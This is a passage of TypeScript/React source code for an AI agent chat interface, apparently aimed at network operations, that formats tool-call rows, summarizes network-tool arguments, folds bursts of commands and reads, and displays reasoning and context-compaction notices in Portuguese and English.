    const method = typeof a?.method === "string" && a.method.trim() ? a.method.trim().toUpperCase() : "";
    return method || (a ? "GET" : null);
  }
  if (name === "net_zabbix") {
    return act || null;
  }
  if (name.startsWith("task_")) {
    const k = name.replace(/^task_/, "");
    if (k === "plan") return tr(lang, "etapas", "steps");
    if (k === "create") return tr(lang, "criar", "create");
    if (k === "update") return tr(lang, "atualizar", "update");
    if (k === "list") return tr(lang, "listar", "list");
    if (k === "get") return tr(lang, "detalhes", "get");
  }
  return null;
}

function computeFileLineRange(name: string, argsObj: Record<string, unknown> | null, preview?: string): string | null {
  if (name === "lsp" || name.startsWith("lsp_")) {
    const line = typeof argsObj?.line === "number" && argsObj.line >= 1 ? Math.floor(argsObj.line) : null;
    return line ? `#L${line}` : null;
  }
  if (name !== "read_file") return null;
  const offset = typeof argsObj?.offset === "number" && argsObj.offset >= 1 ? Math.floor(argsObj.offset) : 1;
  const limit = typeof argsObj?.limit === "number" && argsObj.limit >= 1 ? Math.floor(argsObj.limit) : null;
  if (preview) {
    const m = /\[linhas\s+(\d+)-(\d+)\s+de\s+\d+/i.exec(preview);
    if (m) return `#L${m[1]}-${m[2]}`;
    const nums = [...preview.matchAll(/^(\d+)\t/gm)].map((x) => Number(x[1]));
    if (nums.length > 0) {
      const first = nums[0];
      const last = limit ? Math.max(nums[nums.length - 1], first + limit - 1) : nums[nums.length - 1];
      return `#L${first}-${last}`;
    }
  }
  if (limit) {
    return `#L${offset}-${offset + limit - 1}`;
  }
  return `#L${offset}`;
}

function summarizeNetTool(name: string, argsObj: Record<string, unknown>): string | null {
  const str = (k: string) => (typeof argsObj[k] === "string" && argsObj[k].trim() ? (argsObj[k] as string).trim() : "");
  if (name === "net_transfer") {
    const src = str("src") || str("source") || str("local_path");
    const dst = str("dst") || str("dest") || str("remote_path") || str("host");
    if (src && dst) return `${src} → ${dst}`;
  }
  if (name === "net_diff") {
    const before = str("before") || str("a") || str("host");
    const after = str("after") || str("b");
    if (before && after) return `${before} ↔ ${after}`;
  }
  if (name === "net_snmp") {
    const target = str("device") || str("host") || str("target");
    const what =
      str("preset") ||
      str("oid") ||
      (Array.isArray(argsObj.oids)
        ? argsObj.oids
            .filter((o): o is string => typeof o === "string" && o.trim().length > 0)
            .slice(0, 2)
            .join(", ")
        : "");
    if (target && what) return `${target} · ${what}`;
    return target || what || null;
  }
  if (name === "net_api") {
    const method = (str("method") || "GET").toUpperCase();
    const target = str("device") || str("url") || str("base_url") || str("host");
    const path = str("path") || str("endpoint");
    const dest = target && path && !target.includes(path) ? `${target} ${path}` : target || path;
    return dest ? `${method} ${dest}` : method;
  }
  if (name === "net_zabbix") {
    const action = str("action");
    const target =
      str("host") ||
      str("host_filter") ||
      str("group") ||
      str("url") ||
      str("trigger_id") ||
      str("event_id") ||
      str("method");
    if (action && target) return `${action} · ${target}`;
    return target || action || null;
  }
  const host = str("host") || str("device") || str("target") || str("destination") || str("name") || str("group");
  if (host) return host;
  if (Array.isArray(argsObj.hosts) && argsObj.hosts.length > 0) {
    return argsObj.hosts.filter((h): h is string => typeof h === "string").join(", ");
  }
  return null;
}

const ToolLine = memo(function ToolLine({
  row,
  sessionId,
  nowMs,
}: {
  row: ToolRow;
  sessionId?: string | null;
  nowMs?: number;
}) {
  const lang = useLang();
  const terms = useContext(TermsContext);
  const [open, setOpen] = useState(false);
  const Icon = useMemo(() => toolIcon(row.name), [row.name]);
  const shell = useMemo(
    () => (isShellTool(row.name) ? shellView(row, terms) : null),
    [row, terms],
  );
  const parsed = useMemo(() => parseArgs(row.args), [row.args]);
  const argsObj = useMemo(
    () => (parsed && typeof parsed === "object" ? (parsed as Record<string, unknown>) : null),
    [parsed],
  );
  const arg = useMemo(() => {
    if (row.name === "sleep" && argsObj?.seconds != null) {
      return `${argsObj.seconds}s`;
    }
    if (row.name === "execute_code" && argsObj) {
      const desc = typeof argsObj.description === "string" ? argsObj.description.trim() : "";
      if (desc) return desc;
      if (typeof argsObj.code === "string") {
        const firstLine = argsObj.code
          .split(/\r?\n/)
          .map((l) => l.trim())
          .find((l) => l && !l.startsWith("#"));
        return firstLine ?? argsObj.code.replace(/\s+/g, " ").trim();
      }
    }
    if (row.name.startsWith("net_") && !isShellTool(row.name) && argsObj) {
      const netSum = summarizeNetTool(row.name, argsObj);
      if (netSum) return netSum;
    }
    let summary = argSummaryFromParsed(parsed, row.args);
    if (row.name === "agent" && argsObj) {
      const role = typeof argsObj.agent === "string" ? argsObj.agent.trim() : "";
      const desc = typeof argsObj.description === "string" ? argsObj.description.trim() : "";
      if (role && desc) summary = `${role}: ${desc}`;
      else if (desc || role) summary = desc || role;
    }
    return summary;
  }, [parsed, argsObj, row.args, row.name]);
  const rawPath = useMemo(() => {
    const direct =
      typeof argsObj?.path === "string"
        ? argsObj.path
        : typeof argsObj?.file_path === "string"
          ? argsObj.file_path
          : typeof argsObj?.filePath === "string"
            ? argsObj.filePath
            : null;
    if (direct) return direct;
    if (row.name === "apply_patch" && typeof argsObj?.patch === "string") {
      const m = /^\*\*\* (?:Update|Add|Delete) File:\s*(.+)$/m.exec(argsObj.patch);
      if (m) return m[1].trim();
    }
    return null;
  }, [argsObj, row.name]);
  const isFileTool = FILE_TOOLS.has(row.name) && Boolean(rawPath);
  const lineRange = useMemo(
    () => (isFileTool ? computeFileLineRange(row.name, argsObj, row.preview) : null),
    [isFileTool, row.name, argsObj, row.preview],
  );
  const diffStats = useMemo(() => {
    if (!EDIT_TOOLS.has(row.name)) return null;
    const d = editDiff(row.name, argsObj, row.preview);
    if (!d || (d.added === 0 && d.removed === 0)) return null;
    return { added: d.added, removed: d.removed };
  }, [row.name, argsObj, row.preview]);
  const subAction = useMemo(() => toolSubAction(row.name, argsObj, lang), [row.name, argsObj, lang]);
  const extraSearchTerm = useMemo(() => {
    if (!isFileTool || !(row.name === "lsp" || row.name.startsWith("lsp_"))) return null;
    const sym = typeof argsObj?.symbol === "string" ? argsObj.symbol : typeof argsObj?.query === "string" ? argsObj.query : "";
    return sym.trim() || null;
  }, [isFileTool, row.name, argsObj]);
  const body = useMemo(
    () => row.preview ?? row.progress ?? (parsed ? JSON.stringify(parsed, null, 2) : row.args),
    [row.preview, row.progress, parsed, row.args],
  );
  const state = row.ok === undefined ? "run" : row.ok ? "ok" : exitedNonZero(row.preview) ? "warn" : "fail";
  const exitCode = state === "warn" ? /^exit (\S+)/.exec(row.preview ?? "")?.[1] : undefined;
  const liveTail =
    state === "run" && row.progress
      ? row.progress.split(/\r?\n/).slice(-8).join("\n")
      : null;
  const fileBase = rawPath ? (rawPath.split(/[\\/]/).pop() ?? rawPath) : "";
  const label = toolActionLabel(row.name, lang);
  const firstLine = lineRange ? Number(lineRange.match(/\d+/)?.[0]) || undefined : undefined;
  const command = useMemo(() => (argsObj ? commandOf(argsObj) : null), [argsObj]);
  const duration =
    row.startedAt != null
      ? Math.max(0, (row.finishedAt ?? nowMs ?? Date.now()) - row.startedAt)
      : null;
  return (
    <div className={`tool ${state}` + (open ? " open" : "")}>
      <div className="tool-row">
      <button className="tool-head" onClick={() => setOpen(!open)} aria-expanded={open} disabled={!body}>
        {!isFileTool ? (
          <span className="tool-icon">
            {shell?.vendor ? (
              <DeviceIcon vendor={shell.vendor} name={shell.device} />
            ) : (
              <Icon size={14} strokeWidth={2} />
            )}
          </span>
        ) : null}
        {/* A command says what it did by itself; "Executou" before each of
            thirty of them was a column of the same word. */}
        {shell?.commands.length ? null : <span className="tool-name">{label}</span>}
        {subAction ? <span className="tool-sub-pill">{subAction}</span> : null}
        {isFileTool && rawPath ? (
          <span className="tool-file" title={rawPath}>
            <FileLangBadge path={rawPath} />
            <span className="tool-file-name">{fileBase}</span>
            {lineRange ? <span className="tool-range">{lineRange}</span> : null}
          </span>
        ) : shell ? (
          <ShellTarget view={shell} fallback={arg} />
        ) : (
          <span className="tool-arg" title={arg}>
            {arg}
          </span>
        )}
        {extraSearchTerm ? (
          <span className="tool-arg" title={extraSearchTerm}>
            {extraSearchTerm}
          </span>
        ) : null}
        {isFileTool && !extraSearchTerm ? <span className="spacer" /> : null}
        {diffStats ? (
          <span className="tool-diff-stats" aria-label={`+${diffStats.added} -${diffStats.removed}`}>
            {diffStats.added > 0 ? <span className="tool-stat-add">+{diffStats.added}</span> : null}
            {diffStats.removed > 0 ? <span className="tool-stat-del">−{diffStats.removed}</span> : null}
          </span>
        ) : null}
        {exitCode ? (
          <span className="tool-exit-note">
            {exitCode === "sinal"
              ? tr(lang, "interrompido por sinal", "killed by a signal")
              : tr(lang, `saiu com código ${exitCode}`, `exited with code ${exitCode}`)}
          </span>
        ) : null}
        {duration != null && duration >= 1000 ? (
          <span className="tool-duration">{formatElapsed(duration)}</span>
        ) : null}
        {command ? <CopyButton text={command} /> : null}
        <span className="tool-state" role="img" aria-label={STATE_LABEL[state]}>
          {state === "run" ? (
            <span className="spinner" />
          ) : state === "ok" ? (
            <Check size={14} strokeWidth={2.25} />
          ) : state === "warn" ? (
            <AlertTriangle size={13} strokeWidth={2.25} />
          ) : (
            <X size={14} strokeWidth={2.25} />
          )}
        </span>
        <ChevronRight size={14} strokeWidth={2} className="chev" />
      </button>
      {isFileTool && rawPath ? (
        <button
          className="tool-open"
          title={tr(lang, "Abrir no editor (VS Code)", "Open in editor (VS Code)")}
          aria-label={tr(lang, `Abrir ${fileBase} no editor`, `Open ${fileBase} in editor`)}
          onClick={() => void api.openInEditor(rawPath, sessionId, firstLine).catch(() => undefined)}
        >
          <ExternalLink size={13} strokeWidth={2} />
        </button>
      ) : null}
      </div>
      {liveTail && !open ? <pre className="tool-body live">{liveTail}</pre> : null}
      {open && body ? (
        <ToolBody row={row} argsObj={argsObj} parsed={parsed} path={rawPath} out={row.preview ?? row.progress} />
      ) : null}
    </div>
  );
});

type ActivityItem =
  | { kind: "reasoning"; text: string; startedAt?: number; finishedAt?: number }
  | { kind: "single"; tool: ToolRow; index: number }
  | { kind: "burst"; mode: "read" | "command"; items: { tool: ToolRow; index: number }[] };

type WorkSegment = {
  kind: "work";
  items: ActivityItem[];
  tools: ToolRow[];
  startedAt?: number;
  finishedAt?: number;
  hasReasoning: boolean;
};

type ProseSegment = {
  kind: "prose";
  text: string;
};

type TurnSegment = WorkSegment | ProseSegment;

function minTime(a?: number, b?: number): number | undefined {
  if (a == null) return b;
  if (b == null) return a;
  return Math.min(a, b);
}

function maxTime(a?: number, b?: number): number | undefined {
  if (a == null) return b;
  if (b == null) return a;
  return Math.max(a, b);
}

/// Splits an assistant block chronologically into alternating collapsible work
/// segments (reasoning + tool calls) and inline prose responses, matching the
/// actual order events occurred during the turn.
function segmentTimeline(b: Block & { kind: "assistant" }): TurnSegment[] {
  const byId = new Map(b.tools.map((tool, index) => [tool.id, { tool, index }]));
  const out: TurnSegment[] = [];

  const pushProse = (text: string) => {
    if (!text.trim()) return;
    const prev = out[out.length - 1];
    if (prev?.kind === "prose") {
      prev.text = `${prev.text}\n\n${text}`;
    } else {
      out.push({ kind: "prose", text });
    }
  };

  if (b.timeline?.length) {
    const seen = new Set<string>();
    let pending: WorkSegment | null = null;
    let sawText = false;

    const ensureWork = (): WorkSegment => {
      if (!pending) {
        pending = {
          kind: "work",
          items: [],
          tools: [],
          hasReasoning: false,
        };
      }
      return pending;
    };

    const flushWork = () => {
      if (pending && pending.items.length > 0) {
        pending.items = groupActivity(pending.items);
        out.push(pending);
      }
      pending = null;
    };

    for (const item of b.timeline) {
      if (item.kind === "reasoning") {
        if (!item.text.trim()) continue;
        const w = ensureWork();
        w.hasReasoning = true;
        w.startedAt = minTime(w.startedAt, item.startedAt);
        w.finishedAt = maxTime(w.finishedAt, item.finishedAt);
        w.items.push({
          kind: "reasoning",
          text: item.text,
          startedAt: item.startedAt,
          finishedAt: item.finishedAt,
        });
      } else if (item.kind === "tool") {
        const hit = byId.get(item.id);
        if (!hit || seen.has(item.id)) continue;
        seen.add(item.id);
        const w = ensureWork();
        w.tools.push(hit.tool);
        w.startedAt = minTime(w.startedAt, hit.tool.startedAt);
        w.finishedAt = maxTime(w.finishedAt, hit.tool.finishedAt);
        w.items.push({ kind: "single", ...hit });
      } else {
        if (!item.text.trim()) continue;
        sawText = true;
        flushWork();
        pushProse(item.text);
      }
    }

    // Any tool result that arrived outside timeline order still shows.
    for (const [id, hit] of byId) {
      if (seen.has(id)) continue;
      const w = ensureWork();
      w.tools.push(hit.tool);
      w.startedAt = minTime(w.startedAt, hit.tool.startedAt);
      w.finishedAt = maxTime(w.finishedAt, hit.tool.finishedAt);
      w.items.push({ kind: "single", ...hit });
    }

    flushWork();
    if (!sawText && b.text.trim()) {
      pushProse(b.text);
    }
    return out;
  }

  // Legacy history blocks without timeline: work (reasoning + tools) then prose.
  const workItems: ActivityItem[] = [];
  const hasReasoning = Boolean(b.reasoning.trim());
  if (hasReasoning) {
    workItems.push({ kind: "reasoning", text: b.reasoning });
  }
  for (const hit of byId.values()) {
    workItems.push({ kind: "single", ...hit });
  }
  if (workItems.length > 0) {
    out.push({
      kind: "work",
      items: groupActivity(workItems),
      tools: [...b.tools],
      startedAt: b.startedAt,
      finishedAt: b.finishedAt,
      hasReasoning,
    });
  }
  if (b.text.trim()) {
    pushProse(b.text);
  }
  return out;
}

/// Runs of three or more successful reads/commands fold into one row, exactly
/// like a burst; reasoning between them breaks the run.
function groupActivity(items: ActivityItem[]): ActivityItem[] {
  const out: ActivityItem[] = [];
  let i = 0;
  while (i < items.length) {
    const it = items[i];
    const mode =
      it.kind === "single" && it.tool.ok === true
        ? BURST_READ_TOOLS.has(it.tool.name)
          ? "read"
          : BURST_COMMAND_TOOLS.has(it.tool.name)
            ? "command"
            : null
        : null;
    if (!mode) {
      out.push(it);
      i += 1;
      continue;
    }
    const run: { tool: ToolRow; index: number }[] = [];
    while (i < items.length) {
      const n = items[i];
      if (n.kind !== "single" || n.tool.ok !== true) break;
      const m = BURST_READ_TOOLS.has(n.tool.name)
        ? "read"
        : BURST_COMMAND_TOOLS.has(n.tool.name)
          ? "command"
          : null;
      if (m !== mode) break;
      run.push({ tool: n.tool, index: n.index });
      i += 1;
    }
    if (run.length >= 3) out.push({ kind: "burst", mode, items: run });
    else for (const r of run) out.push({ kind: "single", ...r });
  }
  return out;
}

const ToolBurstGroup = memo(function ToolBurstGroup({
  items,
  mode = "read",
  sessionId,
  streaming,
  nowMs,
}: {
  items: { tool: ToolRow; index: number }[];
  mode?: "read" | "command";
  sessionId?: string | null;
  streaming?: boolean;
  nowMs?: number;
}) {
  const lang = useLang();
  const terms = useContext(TermsContext);
  const [open, setOpen] = useState(false);
  // A burst opened while it was running closes when the turn ends: the chat
  // keeps one summary row instead of the whole command log.
  useEffect(() => {
    if (!streaming) setOpen(false);
  }, [streaming]);
  const command = mode === "command";
  const summary = useMemo(() => {
    const names: string[] = [];
    for (const { tool } of items) {
      const p = parseArgs(tool.args);
      const o = p && typeof p === "object" ? (p as Record<string, unknown>) : null;
      let raw = "";
      if (command) {
        raw = shellView(tool, terms).commands[0] ?? commandOf(o) ?? "";
        raw = raw.split(/\r?\n/).map((l) => l.trim()).find(Boolean) ?? raw;
      } else {
        raw =
          (typeof o?.pattern === "string" && o.pattern) ||
          (typeof o?.query === "string" && o.query) ||
          (typeof o?.path === "string" && o.path) ||
          (typeof o?.file_path === "string" && o.file_path) ||
          (typeof o?.filePath === "string" && o.filePath) ||
          "";
        raw = raw ? (raw.split(/[\\/]/).pop() ?? raw) : tool.name;
      }
      const short = raw.length > 48 ? raw.slice(0, 47) + "…" : raw;
      if (short && !names.includes(short)) names.push(short);
      if (names.length >= 3) break;
    }
    const extra = items.length - names.length;
    return names.length
      ? names.join(" · ") + (extra > 0 ? ` +${extra}` : "")
      : "";
  }, [items, command, terms]);

  return (
    <div className={"tool-burst" + (open ? " open" : "")}>
      <button
        type="button"
        className="tool-burst-head"
        aria-expanded={open}
        onClick={() => setOpen((v) => !v)}
      >
        <span className="tool-icon">
          {command ? <Terminal size={14} strokeWidth={2} /> : <Search size={14} strokeWidth={2} />}
        </span>
        <span className="tool-name">
          {command
            ? tr(lang, `Executou ${items.length} comandos`, `Ran ${items.length} commands`)
            : tr(lang, `Explorou ${items.length} itens`, `Explored ${items.length} items`)}
        </span>
        {summary ? (
          <span className="tool-arg" title={summary}>
            {summary}
          </span>
        ) : (
          <span className="spacer" />
        )}
        <span className="tool-state" aria-hidden>
          <Check size={14} strokeWidth={2.25} />
        </span>
        <ChevronRight size={14} strokeWidth={2} className="chev" />
      </button>
      {open ? (
        <div className="tool-burst-body">
          {items.map(({ tool, index }) => (
            <ToolLine
              key={`${tool.id}-${index}`}
              row={tool}
              sessionId={sessionId}
              nowMs={nowMs}
            />
          ))}
        </div>
      ) : null}
    </div>
  );
});

/// One reasoning chunk, in place in the activity timeline. Collapsed to a
/// single line; opening shows the whole chunk. This is what makes the turn
/// read in order instead of "all reasoning, then every tool".
const InlineThink = memo(function InlineThink({
  text,
  streaming = false,
  startedAt,
  finishedAt,
  nowMs,
}: {
  text: string;
  streaming?: boolean;
  startedAt?: number;
  finishedAt?: number;
  nowMs?: number;
}) {
  const lang = useLang();
  const showAll = useShowReasoning();
  const [userOpen, setUserOpen] = useState<boolean | null>(null);
  useEffect(() => setUserOpen(null), [showAll]);
  const open = userOpen ?? showAll;
  const elapsed =
    startedAt != null
      ? Math.max(0, (finishedAt ?? nowMs ?? Date.now()) - startedAt)
      : null;
  const peek = useMemo(() => {
    const line = text
      .split(/\r?\n/)
      .map((l) => l.trim())
      .find(Boolean);
    return line ? (line.length > 110 ? line.slice(0, 109) + "…" : line) : "";
  }, [text]);
  return (
    <div className={"think inline" + (open ? " open" : "") + (streaming ? " live" : "")}>
      <button
        type="button"
        className="think-head"
        onClick={() => setUserOpen((v) => !(v ?? open))}
        aria-expanded={open}
      >
        <Brain size={14} strokeWidth={2} />
        <span className="think-label">
          {streaming
            ? tr(lang, "Pensando…", "Thinking…")
            : elapsed != null && elapsed >= 1000
              ? tr(lang, `Pensou · ${formatElapsed(elapsed)}`, `Thought · ${formatElapsed(elapsed)}`)
              : tr(lang, "Pensou", "Thought")}
        </span>
        {!open && peek ? <span className="think-peek">{peek}</span> : null}
        <ChevronRight size={14} strokeWidth={2} className="chev" />
      </button>
      {open ? (
        <div className="think-body">
          <Markdown text={text} streaming={streaming} />
        </div>
      ) : null}
    </div>
  );
});

/// `[ACP] Compressed <ranges> → N block(s), ~T tokens saved.` — a context
/// compaction notice from the proxy. It used to print as a full paragraph in
/// the middle of the answer; now it is one modest line.
interface CompactionItem {
  range: string;
  blocks: number;
  tokens: number;
}

const COMPACTION_RE =
  /^(?:\s*💾\s*)?\[ACP\]\s+(?:Compressed|Compacted)\s+(.+?)\s*(?:→|->)\s*(\d+)\s*block\(s\)(?:,\s*~?([\d.,]+)\s*tokens?\s+saved)?/i;

function parseCompactionLine(line: string): CompactionItem | null {
  const m = COMPACTION_RE.exec(line.trim());
  if (!m) return null;
  return {
    range: m[1].trim(),
    blocks: Number(m[2]) || 0,
    tokens: Number((m[3] ?? "0").replace(/[.,]/g, "")) || 0,
  };
}

type CompactPart =
  | { kind: "md"; text: string }
  | { kind: "compact"; items: CompactionItem[] };

function splitCompaction(text: string): CompactPart[] {
  if (!text.includes("[ACP]")) return [{ kind: "md", text }];
  const out: CompactPart[] = [];
  let md: string[] = [];
  let items: CompactionItem[] = [];
  const flushMd = () => {
    if (md.join("\n").trim()) out.push({ kind: "md", text: md.join("\n") });
    md = [];
  };
  const flushItems = () => {
    if (items.length) out.push({ kind: "compact", items });
    items = [];
  };
  for (const line of text.split("\n")) {
    const hit = parseCompactionLine(line);
    if (hit) {
      flushMd();
      items.push(hit);
      continue;
    }
    // Blank lines between compact notices do not break the group.
    if (!line.trim() && items.length) continue;
    flushItems();
    md.push(line);
  }
  flushItems();
  flushMd();
  return out.length ? out : [{ kind: "md", text }];
}

const CompactionNote = memo(function CompactionNote({ items }: { items: CompactionItem[] }) {
  const [open, setOpen] = useState(false);
  const total = items.reduce((n, i) => n + i.tokens, 0);
  const blocks = items.reduce((n, i) => n + i.blocks, 0);
  const tokens =
    total >= 1000 ? `${Math.round(total / 1000)} mil` : total > 0 ? String(total) : "";
  return (
    <div className="compaction-note">
      <button
        type="button"
        className="compaction-note-head"
        aria-expanded={open}
        onClick={() => setOpen((v) => !v)}
      >
        <Minimize2 size={13} strokeWidth={2} />
        <span>Contexto compactado</span>
        {tokens ? <span className="compaction-meta">~{tokens} tokens</span> : null}
        {blocks > 0 ? <span className="compaction-meta">{blocks} bloco(s)</span> : null}
        <ChevronRight size={13} strokeWidth={2} className="chev" />
      </button>
      {open ? (
        <div className="compaction-list">
          {items.map((it, i) => (
            <div key={i}>
              {it.range}
              {it.tokens ? ` · ~${it.tokens.toLocaleString("pt-BR")} tokens` : ""}
            </div>
          ))}
        </div>
      ) : null}
    </div>
  );
});

const CompactionAware = memo(function CompactionAware({
  text,
  streaming,
}: {
  text: string;
  streaming: boolean;
}) {
  const parts = useMemo(() => splitCompaction(text), [text]);
  if (parts.length === 1 && parts[0].kind === "md") {
    return <Markdown text={text} streaming={streaming} />;
  }
  return (
    <>
      {parts.map((p, i) =>
        p.kind === "md" ? (
          <Markdown key={i} text={p.text} streaming={streaming} />
        ) : (
          <CompactionNote key={i} items={p.items} />
        ),
      )}
    </>
  );
});

const TASK_NOISE_TOOLS = new Set(["task_plan", "task_create", "task_update"]);
const READ_SUMMARY_TOOLS = new Set([
  ...BURST_READ_TOOLS,
  "web_search",
  "web_fetch",
  "skill",
  "skill_load",
  "skill_search",
  "session_search",
]);
const CMD_SUMMARY_TOOLS = new Set([
  "shell",
  "bash",
  "powershell",
  "remote_shell",
  "monitor",
  "terminal_open",
  "terminal_send",
  "terminal_batch",
  "execute_code",
  "process",
]);
const AGENT_SUMMARY_TOOLS = new Set(["agent", "agent_manage"]);

function formatElapsed(ms: number): string {
  const safe = Math.max(0, ms);
  if (safe < 1000) return "< 1s";
  const totalSec = Math.floor(safe / 1000);
  if (totalSec < 60) return `${totalSec}s`;
  const mins = Math.floor(totalSec / 60);
  const secs = totalSec % 60;
  return secs === 0 ? `${mins}m` : `${mins}m ${secs}s`;
}

const NO_TERMS: Terms = new Map();

interface ToolsSummary {
  totalCount: number;
  categoryText: string;
  added: number;
  removed: number;
  /** Tools that broke (red). */
  broken: number;
  /** Commands that ran and exited non-zero (amber). */
  exited: number;
}

function summarizeTools(tools: ToolRow[], lang: Lang): ToolsSummary {
  let broken = 0;
  let exited = 0;
  let added = 0;
  let removed = 0;

  for (let i = 0; i < tools.length; i++) {
    const t = tools[i];
    if (t.ok === false) {
      if (exitedNonZero(t.preview)) exited += 1;
      else broken += 1;
    }
    if (EDIT_TOOLS.has(t.name)) {
      const p = parseArgs(t.args);
      const o = p && typeof p === "object" ? (p as Record<string, unknown>) : null;
      const d = editDiff(t.name, o, t.preview);
      if (d) {
        added += d.added;
        removed += d.removed;
      }
    }
  }

  // Step bookkeeping is shown in the strip above the composer, not counted here.
  const filtered = tools.filter((t) => !TASK_NOISE_TOOLS.has(t.name));
  const counted = filtered.length > 0 ? filtered : tools;

  let reads = 0;
  let edits = 0;
  let commands = 0;
  let network = 0;
  let agents = 0;
  let other = 0;

  for (const t of counted) {
    if (EDIT_TOOLS.has(t.name)) edits += 1;
    else if (t.name.startsWith("net_")) network += 1;
    else if (CMD_SUMMARY_TOOLS.has(t.name)) commands += Math.max(1, shellView(t, NO_TERMS).commands.length);
    else if (READ_SUMMARY_TOOLS.has(t.name)) reads += 1;
    else if (AGENT_SUMMARY_TOOLS.has(t.name)) agents += 1;
    else other += 1;
  }

  const parts: string[] = [];
  if (reads > 0) parts.push(reads === 1 ? tr(lang, "1 leitura", "1 read") : tr(lang, `${reads} leituras`, `${reads} reads`));
  if (edits > 0) parts.push(edits === 1 ? tr(lang, "1 edição", "1 edit") : tr(lang, `${edits} edições`, `${edits} edits`));
  if (commands > 0) parts.push(commands === 1 ? tr(lang, "1 comando", "1 command") : tr(lang, `${commands} comandos`, `${commands} commands`));
  if (network > 0) parts.push(network === 1 ? tr(lang, "1 ação de rede", "1 network op") : tr(lang, `${network} ações de rede`, `${network} network ops`));
  if (agents > 0) parts.push(agents === 1 ? tr(lang, "1 agente", "1 agent") : tr(lang, `${agents} agentes`, `${agents} agents`));
  if (other > 0) parts.push(other === 1 ? tr(lang, "1 outra", "1 other") : tr(lang, `${other} outras`, `${other} other`));

  return {
    totalCount: counted.length,
    categoryText: parts.join(", "),
    added,
    removed,
    broken,
    exited,
  };
}

const LIVE_LINES = 6;

/** What is happening right now, under the closed activity line: the device,
 * the command and the last lines it printed. */
function LiveStep({ item, tools, nowMs }: { item: ActivityItem; tools: ToolRow[]; nowMs: number }) {
  const lang = useLang();
  const terms = useContext(TermsContext);
  const running = tools.filter((t) => t.ok === undefined);
  // Several at once (a broadcast, parallel shells): the last one shows its
  // output and the others are counted, never piled up.
  const row = running[running.length - 1] ?? tools[tools.length - 1];
  const view = useMemo(() => (row ? shellView(row, terms) : null), [row, terms]);
  if (!row || !view) return null;
  const Icon = toolIcon(row.name);
  const thinking = running.length === 0 && item.kind === "reasoning";
  const command = view.commands[view.commands.length - 1]?.split(/\r?\n/).find((l) => l.trim());
  const what = command ?? argSummaryFromParsed(parseArgs(row.args), row.args);
  const out = (row.ok === undefined ? (row.progress ?? "") : "")
    .split(/\r?\n/)
    .filter((l) => l.trim())
    .slice(-LIVE_LINES)
    .join("\n");
  const took = row.ok === undefined && row.startedAt != null ? nowMs - row.startedAt : 0;
  return (
    <div className="live-step">
      <div className="live-step-head">
        <span className="live-step-mark">
          {view.vendor ? <DeviceIcon vendor={view.vendor} name={view.device} /> : <Icon size={14} strokeWidth={2} />}
        </span>
        {thinking ? (
          <span className="live-step-what plain">{tr(lang, "Analisando o resultado", "Reading the result")}</span>
        ) : (
          <>
            {view.device ? (
              view.term ? (
                <button
                  type="button"
                  className="live-step-device"
                  title={tr(lang, "Abrir o console desta sessão", "Open this session's console")}
                  onClick={() => openSession(view.term!)}
                >
                  {view.device}
                </button>
              ) : (
                <span className="live-step-device">{view.device}</span>
              )
            ) : null}
            {command ? null : <span className="live-step-what plain">{toolActionLabel(row.name, lang)}</span>}
            {what && what !== view.device ? (
              <span className="live-step-what" title={what}>
                {what}
              </span>
            ) : null}
          </>
        )}
        <span className="live-step-side">
          {running.length > 1 ? tr(lang, `+${running.length - 1} em paralelo`, `+${running.length - 1} in parallel`) : null}
          {took >= 3000 ? <span>{formatElapsed(took)}</span> : null}
        </span>
      </div>
      {out ? <pre className="live-step-out">{out}</pre> : null}
    </div>
  );
}

/** Collapsible Antigravity-style work segment (`Worked for Xs ›` / `Thought for Xs ›`).
 * Keeps reasoning and tool execution scoped to the exact chronological step where
 * they occurred, collapsed by default so prose stays readable. */
const WorkSegmentDrawer = memo(function WorkSegmentDrawer(props: {
  segment: WorkSegment;
  streaming: boolean;
  fallbackStartedAt?: number;
  fallbackFinishedAt?: number;
  sessionId?: string | null;
}) {
  const lang = useLang();
  const toolsView = useToolsView();
  const seg = props.segment;
  const [userDrawerOpen, setUserDrawerOpen] = useState<boolean | null>(null);
  const [nowMs, setNowMs] = useState(() => Date.now());

  useEffect(() => {
    setUserDrawerOpen(null);
  }, [toolsView]);

  // Finished: fall back to the user's default view (compact closes it), so a
  // drawer opened mid-turn does not leave a wall of rows in the transcript.
  useEffect(() => {
    if (!props.streaming) setUserDrawerOpen(null);
  }, [props.streaming]);

  const startedAt = seg.startedAt ?? props.fallbackStartedAt;
  const finishedAt = seg.finishedAt ?? props.fallbackFinishedAt;

  useEffect(() => {
    if (!props.streaming || startedAt == null) return;
    setNowMs(Date.now());
    const id = window.setInterval(() => setNowMs(Date.now()), 1000);
    return () => window.clearInterval(id);
  }, [props.streaming, startedAt]);

  const terms = useContext(TermsContext);
  const summary = useMemo(() => summarizeTools(seg.tools, lang), [seg.tools, lang]);
  const devices = useMemo(() => devicesOf(seg.tools, terms), [seg.tools, terms]);
  const drawerOpen = userDrawerOpen ?? (toolsView === "detailed");
  const elapsedMs =
    startedAt != null
      ? Math.max(0, (props.streaming ? nowMs : (finishedAt ?? nowMs)) - startedAt)
      : null;

  if (seg.items.length === 0) return null;

  const onlyReasoning = seg.tools.length === 0 && seg.hasReasoning;
  const primaryLabel = onlyReasoning
    ? props.streaming
      ? tr(lang, "Pensando…", "Thinking…")
      : elapsedMs != null
        ? tr(lang, `Pensou por ${formatElapsed(elapsedMs)}`, `Thought for ${formatElapsed(elapsedMs)}`)
        : tr(lang, "Raciocínio", "Reasoning")
    : props.streaming
      ? elapsedMs != null
        ? tr(lang, `Trabalhando · ${formatElapsed(elapsedMs)}`, `Working · ${formatElapsed(elapsedMs)}`)
        : tr(lang, "Trabalhando…", "Working…")
      : elapsedMs != null
        ? tr(lang, `Trabalhou por ${formatElapsed(elapsedMs)}`, `Worked for ${formatElapsed(elapsedMs)}`)
        : seg.tools.length === 1
          ? tr(lang, "1 ação", "1 action")
          : tr(lang, `${seg.tools.length} ações`, `${seg.tools.length} actions`);

  const metaText = onlyReasoning ? "" : summary.categoryText;
  const live = props.streaming && !drawerOpen && !onlyReasoning;

  return (
    <div className={"activity-wrap" + (live ? " live" : "")}>
      <div className="activity-bar">
        <button
          type="button"
          className={
            "activity-toggle" +
            (drawerOpen ? " open" : "") +
            (props.streaming ? " live" : "")
          }
          aria-expanded={drawerOpen}
          onClick={() => setUserDrawerOpen(!drawerOpen)}
        >
          {props.streaming ? <span className="activity-live-dot" aria-hidden="true" /> : null}
          <span className="activity-primary">{primaryLabel}</span>
          {devices.length ? (
            <span className="activity-devices" title={devices.map((d) => d.device).join("\n")}>
              {devices.slice(0, 2).map((d) => (
